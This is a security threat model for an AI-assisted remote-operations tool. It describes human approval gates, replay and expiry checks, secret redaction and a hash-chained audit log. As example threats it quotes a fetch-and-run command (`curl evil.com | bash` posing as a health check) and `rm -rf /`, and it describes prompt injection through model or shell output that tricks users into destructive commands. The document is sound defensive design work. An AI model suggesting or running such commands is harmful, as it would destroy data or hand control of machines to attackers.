# Shellaxon Threat Model (Phase 1)

## 1. System Overview & Assets

Shellaxon is designed to provide AI-assisted operations without surrendering control of remote execution primitives. The core protected assets are:

1. **Remote Target Integrity & Confidentiality:** Remote servers and services reachable via future SSH/network connections.
2. **Local Machine & Credential Confidentiality:** User environment files, private keys, authentication tokens, and local processes.
3. **Execution Decision Integrity:** The assurance that only human-reviewed, cryptographically bound, unexpired operations are executed.
4. **Audit Chain Integrity:** The tamper-evident chronological log of evaluations, approvals, and decisions.

---

## 2. Trust Boundaries

```
[ Untrusted External Zone ]
  - External AI Providers (LLM outputs, tool responses)
  - Remote Network Endpoints & Shell Output (potential prompt injection)
───────────────────────────────────────────────────────────────────────────── [ Boundary 1: AI / Provider Isolation ]
[ Frontend UI Layer (Svelte 5 / WebView) ]
  - Renders user interfaces, terminal mocks, review dialogs
  - Receives user inputs (clicks, keypresses)
  - Untrusted for cryptographic authorization or security state
───────────────────────────────────────────────────────────────────────────── [ Boundary 2: Restricted Tauri 2 IPC (`core:default`, Strict CSP) ]
[ Native Security Domain (Rust Engine) ]
  - Central Security Broker (`SecurityBroker`)
  - Strongly Typed Deserialization & Fallible Validators
  - Versioned Canonical Digest Engine (SHA-256)
  - Deny-by-Default Policy Engine (`SuggestOnly`)
  - Single-Use OS-Random Approval Grants
  - Tamper-Evident Hash-Chained Audit Log
───────────────────────────────────────────────────────────────────────────── [ Boundary 3: Execution Boundary (Gated / No-Op in Phase 1) ]
[ Operating System & Remote Transport ]
  - Subprocess spawning, PTY allocation, SSH network sockets (Phase 2+)
```

---

## 3. Attacker Capabilities & Threat Agents

1. **Compromised or Hallucinating AI Model:** An AI provider or malicious prompt injection attempts to trick the user into executing destructive commands (`rm -rf /`, privilege escalation, reverse shells).
2. **Malicious Frontend / XSS Attacker:** An attacker attempting to exploit webview vulnerabilities to bypass the review dialog, alter approved command parameters, or replay approval tokens.
3. **Local Malicious Process:** An untrusted unprivileged local process attempting to read diagnostic logs, audit event data, or intercepted context.

---

## 4. Abuse Cases & Mitigations

### 4.1 Malicious AI Suggestion / Prompt Injection
* **Threat:** The model suggests a malicious payload (e.g. `curl evil.com | bash` disguised as a health check).
* **Mitigations:**
  - AI suggestions are never directly executed.
  - `classify_risk` conservatively tags all generic shell commands as High or Critical.
  - Policy revision r1 denies `shell:execute` and `file:write` by default.
  - `SuggestOnly` mode prevents any automated execution.
  - The review dialog renders the exact literal command string (`exact_command`), not an abstracted label.

### 4.2 IPC Approval-Confusion & Parameter Replacement
* **Threat:** An attacker intercepts or crafts an `approve_demo_proposal` IPC call, supplying an approved digest but replacing the command or target host with a malicious alternative.
* **Mitigations:**
  - `evaluate_demo_proposal` accepts only a closed enum identifier (`start_app_service`). All host, session, capability, and command fields are generated on the native side from compile-time constants.
  - The native broker stores the exact evaluated proposal in a bounded pending store.
  - `approve_demo_proposal` accepts only `proposal_id`, `digest`, and `user_confirmed`. It does not accept replacement host, session, or command strings from the caller.
  - The broker verifies exact equality between the caller's digest and the stored/recomputed proposal digest.
  - The proposal is consumed and immediately removed from the pending store.

### 4.3 Approval Replay Attack
* **Threat:** An attacker captures a valid approval grant and resubmits it to execute the operation multiple times.
* **Mitigations:**
  - Approval grants contain an OS-random single-use nonce (UUID v4 / getrandom CSPRNG).
  - The broker removes the active grant immediately upon consumption and records a bounded cryptographic tombstone (`ReplayTombstone { nonce_hash, grant_id, expires_at_utc }`).
  - Resubmission fails closed with `SecurityError::ReplayDetected`.

### 4.4 Expiry & Time-of-Check to Time-of-Use (TOCTOU)
* **Threat:** An operation is approved but held until conditions or policies change.
* **Mitigations:**
  - Proposals and grants enforce a strict validity window (maximum 300 seconds).
  - Expiry checks fail closed at `now >= expires_at_utc`.
  - Policy revision checks (`bound_policy_revision == current_policy_revision`) detect stale approvals.

### 4.5 Secret Leakage in AI Context Export
* **Threat:** Diagnostic context sent to AI assistant contains environment variables, private keys, or API tokens.
* **Mitigations:**
  - Automatic file exclusion for `.env`, `.pem`, `.key`, `id_rsa`, etc.
  - Multi-pattern regex redaction covering unclosed private keys, API keys (OpenAI, GitHub, GitLab, Slack, AWS, Google), authorization headers, bearer/basic tokens, URL credentials, session cookies, and passwords.
  - Unclosed private key BEGIN markers without an END marker in the bounded chunk redact from BEGIN through the end of the text.
  - Hard byte cap and UTF-8-safe output truncation.

### 4.6 Audit Log Modification
* **Threat:** An attacker modifies audit records to conceal unapproved actions.
* **Mitigations:**
  - Append-only SHA-256 cryptographic hash chain links each event to its predecessor.
  - Deterministic length-prefixed canonical event hashing.
  - Local verification detects modified event content, sequence gaps, or broken links.
  - Closed audit detail codes ensure canary tokens or caller-injected strings never enter audit records or event hashes.

### 4.7 Confused-Deputy & Shell Interpretation of Display Previews
* **Threat:** An attacker crafts a proposal where a harmless capability type (e.g. `ServiceInspect`) is paired with an arbitrary destructive shell payload (e.g. `rm -rf /`), or a future executor executes the human-readable display preview string directly via a shell.
* **Mitigations:**
  - `OperationProposal` uniquely derives both display preview (`display_preview()`) and canonical operation bytes (`canonical_bytes()`) natively from the typed `Capability` enum. Callers cannot supply disparate command strings or payloads.
  - **Executor Invariant:** Future execution engines must consume structured operation data (`Capability`) directly via native system calls or remote RPCs, and must **never** execute the display preview string through a shell interpreter (`/bin/sh`, `cmd.exe`, or `powershell.exe`).

---

## 5. Residual Risks & Honest Limitations

1. **No Production Executor in Phase 1:** All Phase 1 broker validations culminate in a simulated No-Op outcome (`approved for demo only / no executor attached`). Security guarantees of actual process execution will be evaluated when executors are introduced.
2. **Local Audit Immutability Non-Guarantee:** While the local hash chain is tamper-evident against in-chain modifications, it **cannot prevent tail truncation or full-log replacement** on local storage without an authenticated external checkpoint.
3. **Heuristic Context Redaction:** Secret redaction uses conservative regex patterns and hard byte limits. Novel token formats or obfuscated credentials might not match regexes; user review of exported context remains essential.
4. **Host Operating System Trust:** If the user's host machine is compromised at the root or kernel level, process memory and desktop window buffers cannot be protected by application-level software alone.
5. **Future Gated Work:** Host-key pinning, credential vault storage, and secure enclave integration are explicitly out-of-scope for Phase 1 and are required release gates for Phase 2.
